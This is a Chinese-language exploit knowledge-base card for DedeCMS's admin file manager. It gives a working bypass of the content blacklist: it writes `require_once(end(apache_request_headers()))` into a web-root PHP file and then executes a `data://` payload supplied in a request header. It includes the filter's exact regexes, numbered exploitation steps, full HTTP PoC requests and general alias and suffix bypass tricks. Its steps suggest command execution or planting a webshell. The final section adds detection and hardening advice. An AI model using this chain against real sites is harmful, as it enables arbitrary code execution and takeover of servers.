---
id: web-php-rce-dedecms-filemanage-apache-request-headers-require-once-data
title: DedeCMS 后台文件管理器恶意代码过滤绕过：require_once 后缀逃出函数名黑名单，apache_request_headers+end 取请求头 data:// 负载执行 PHP
type: scenario
domain: web
path: web/php/rce
technique: dedecms-file-manage-blacklist-alias-and-name-suffix-bypass-apache-request-headers-data-wrapper
tags:
- php
- dedecms
- cms
- waf-bypass
- blacklist-bypass
- function-alias
- file-manager
- require-once
- data-wrapper
- getshell
- backend
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1181
  verified_at: '2026-12-13T18:36:33+08:00'
  notes: 已对照原文全文与6张图核对：file_manage_control.php写入点、getallheaders别名apache_request_headers、require_once下划线不命中require黑名单、end取请求头、data协议包含链与原POC一致；allow_url_include依赖为原环境推断未在文中显式验证
url: /docs/web/php/rce/web-php-rce-dedecms-filemanage-apache-request-headers-require-once-data/
draft: false
kb_aliases:
- 织梦文件管理器 getshell
- file_manage_control.php 恶意代码检测绕过
- getallheaders 别名 apache_request_headers 绕过
- require_once 下划线后缀绕过 require 黑名单
- 请求头传 data:// 负载执行代码
- 后台文件编辑 WAF 绕过
---

## 一句话结论

DedeCMS 后台“文件管理器”保存文件时会对内容做恶意代码黑名单检测，但该黑名单按“函数名紧跟调用符号”逐项正则匹配且漏掉别名与带后缀的写法：`require_once(` 因 `require` 后是下划线 `_` 而不命中 `require` 规则，`apache_request_headers()` 因只禁了 `getallheaders` 而未被拦。于是向 web 根内的 `.php` 写入不含口令与 `$` 的一行 `<?php require_once(end(apache_request_headers()));`，再访问该文件并在请求头里带 `data://text/plain,<?php ...?>` 负载，运行时由 `end()` 取到请求头值交给 `require_once` 包含执行，即可执行任意 PHP 代码；真正的恶意代码只存在于请求头，全程不经过后台过滤。

## 原理

- **写入点**：后台 → 模块 → 文件管理器（`dede/file_manage_control.php`）的编辑/保存分支，经 `CheckPurview('plus_文件管理器')` 后接收 `filename`、`activepath`、`str` 等参数，把 `str` 原样写入目标文件。保存前先删除块注释（`preg_replace("#(/\*)[\s\S]*(\*/)#i", '', $str)`），再做两层恶意代码检测。
- **第一层（函数名/超全局黑名单）**：`$cfg_disable_funs` 含 `phpinfo,eval,assert,exec,passthru,shell_exec,system,proc_open,popen,curl_exec,curl_multi_exec,parse_ini_file,show_source,file_put_contents,fsockopen,fopen,fwrite,preg_replace`，以及 `[$]GLOBALS,[$]_GET,[$]_POST,[$]_REQUEST,[$]_FILES,[$]_COOKIE,[$]_SERVER,include,require,create_function,array_map,call_user_func,call_user_func_array,array_filert,getallheaders` 等；对每一项用 `#[^a-z]+['\"]*{name}['\"]*[\s]*[([{']#i` 匹配 ` {$str}`。即：名字左侧要求非字母字符、右侧（可隔空白）必须是 `(` `[` `{` `'` 之一。
- **第二层（PHP 上下文动态调用）**：若内容匹配 `#^[\s\S]+<\?(php|=)?[\s]+#i`（出现 `<?php`/`<?=` 且标签后有空白），再检查三条：`$变量(...);` 形式的变量函数调用、`@$变量(...)`、反引号命令执行。
- **三个缺口拼成完整链**：
  1. **别名漏禁**：黑名单禁的是 `getallheaders`，但 `apache_request_headers()` 是它的别名（手册标注在 Apache/FastCGI/CLI/FPM 下可用），不在列表里，直接可用。
  2. **后缀破坏匹配**：黑名单每项要求函数名后紧跟调用符号，而 PHP 的真实函数名是 `require_once`；`require` 后面跟着 `_`，不满足 `[([{']`，因此 `require_once(...)` 不命中 `require` 规则（`include_once` 同理）。同理，payload 中不出现 `$`，第二层三条正则（`$变量(`、`@$变量(`、反引号）全部失配。
  3. **取值通道外置**：`$_GET`/`$_POST` 等超全局字面量被禁、`$变量(...)` 动态调用被禁，于是改用无参函数取值：`apache_request_headers()` 返回全部请求头数组，`end()` 返回数组最后一个元素。请求头值可由客户端任意构造（可含 `data://`、`<?php` 等字符），从而绕过“过滤只审查落盘源码、不审查运行时请求头”的盲区。
- **执行原理**：写入的 `<?php\r\nrequire_once(end(apache_request_headers()));` 被访问时，`end(apache_request_headers())` 取得负载头（如 `data://text/plain,<?php phpinfo();?>`），`require_once` 包含该 `data://` 流并按 PHP 解析执行。`data://` 包装器包含执行要求 `allow_url_include=On`（原环境 phpStudy 默认 PHP 7.3.4 Apache 满足）。
- **为什么整体成立**：过滤器是纯文本黑名单而非语法级分析——它只按字面检查被禁函数名与 `$` 调用形态，既不解析函数名完整标识符，也不做别名归一化，更看不到运行时从请求头流入的二次代码；`require_once` 本身是合法的文件包含语义，直到运行期才被赋予恶意输入。

## 触发条件

- 已取得 DedeCMS 后台会话且通过 `CheckPurview('plus_文件管理器')`（超级管理员默认具备）；`token`、`backurl` 等字段按目标表单提交。
- 目标 `allow_url_include=On`（`data://` 包含执行的必要条件；phpStudy 等集成环境常默认开启）。
- 可写入并访问 web 根内某个 `.php` 文件（编辑已有文件或经文件管理器新建）；覆盖已有文件前需备份。
- `apache_request_headers()` 在目标 SAPI 可用（原文环境为 Apache + PHP 7.3.4）；`end()` 取到的是请求头数组的最后一个元素，负载头需在运行时排序为最后一项。
- 黑名单未补上 `apache_request_headers` 且未改为带标识符边界的匹配方式。

## 利用步骤

1. 登录后台，进入“模块 → 文件管理器”，打开站点根目录，确认 `index.php` 等文件可编辑（页面提供编辑入口）。
2. 选择目标 `.php`（建议先备份原内容；也可新建文件），在编辑框提交一行内容：

   ```php
   <?php
   require_once(end(apache_request_headers()));
   ```

   `str` 参数形如 `<?php\r\nrequire_once(end(apache_request_headers()));`，保存后页面提示保存成功、不再出现“当前页面中存在恶意代码”。
3. 访问该文件，同时加入自定义请求头携带负载，例如 `rce: data://text/plain,<?php phpinfo();?>`；该负载头需成为 `apache_request_headers()` 数组的最后一项（原文用 `rce` 头即成功，若目标对请求头重排可在实际请求中调整其位置到最后）。
4. 页面回显 `phpinfo()` 即打通；把负载换成任意 PHP 代码（如命令执行、写 webshell），之后恢复原文件内容。

## PoC

保存（关键字段）：

```http
POST /dede/file_manage_control.php HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: <管理员会话>

fmdo=edit&backurl=&token=&activepath=&filename=index.php&str=%3C%3Fphp%0D%0Arequire_once%28end%28apache_request_headers%28%29%29%29%3B&B1=<保存>
```

即写入内容为 `<?php\r\nrequire_once(end(apache_request_headers()));`。

执行：

```http
GET /index.php HTTP/1.1
Host: <target>
rce: data://text/plain,<?php phpinfo();?>
```

响应中出现 `PHP Version` 信息即证明任意 PHP 代码执行成功。

## 变体与关联

- **同一绕过思路的推广**：黑名单里 `include` 同样拦不住 `include_once`；`getallheaders` 被禁时可试其别名 `apache_request_headers`。凡是“逐项函数名 + 调用符号”的黑名单，都可能被同名变体（`*_once`）、别名、命名空间前缀（`\system`）等绕过，前提是调用形态仍合法。
- **请求头取值通道的其它形态**：无参数场景常见的 `eval(end(getallheaders()))` 与本卡同源（见 [[web-php-rce-no-param-header-channel-end-array-shift]]）；本卡的区别是用于绕过 DedeCMS 后台文件编辑的内容过滤，且把“写文件”与“执行代码”分成了两步。
- **同后台文件管理器的其它绕过**：扩展名黑名单方向可写 `.htm` 模板再借模板 include 执行（见 [[web-php-rce-dedecms-filemanage-htm-extension-blacklist-template-include]]）；本卡走的是内容检测绕过 + `require_once` 伪协议方向，两者触发面与 payload 均不同。
- **若 `allow_url_include=Off`**：`data://` 包含失效，需要改用其它可包含的本地载体（日志、session、上传临时文件）或先找可写 PHP 的其它落点；此时本卡第一步的过滤绕过仍成立，但执行段需重做。
- **若过滤器升级**：补禁 `apache_request_headers`、把匹配改为带 `[a-z0-9_]` 边界、拒绝 `require/include` 的 `*_once` 变体与流包装器，本链失效。

## 检测与防御

- 后台文件编辑内容审查改为语法级（token/ AST）检查：按完整函数标识符匹配（`require_once`、`include_once` 不应被 `require`/`include` 规则遗漏）、解析别名并统一归一化，禁止 `require/include` 引用任何流包装器。
- 生产环境 `allow_url_include=Off`；`data://`、`php://` 等包装器在包含语境不可用。
- 收敛后台“文件管理器”权限：非必要不授予；对 web 根内 `.php` 的在线编辑加二次确认、留备份并记录审计日志。
- 日志侧告警：保存内容中出现 `require_once`/`include_once` 且参数为 `apache_request_headers`/`getallheaders`/`end`；访问请求头中出现 `data://`、`php://`、`<?php` 等特征；对后台修改 `index.php` 等入口文件的行为重点监控。
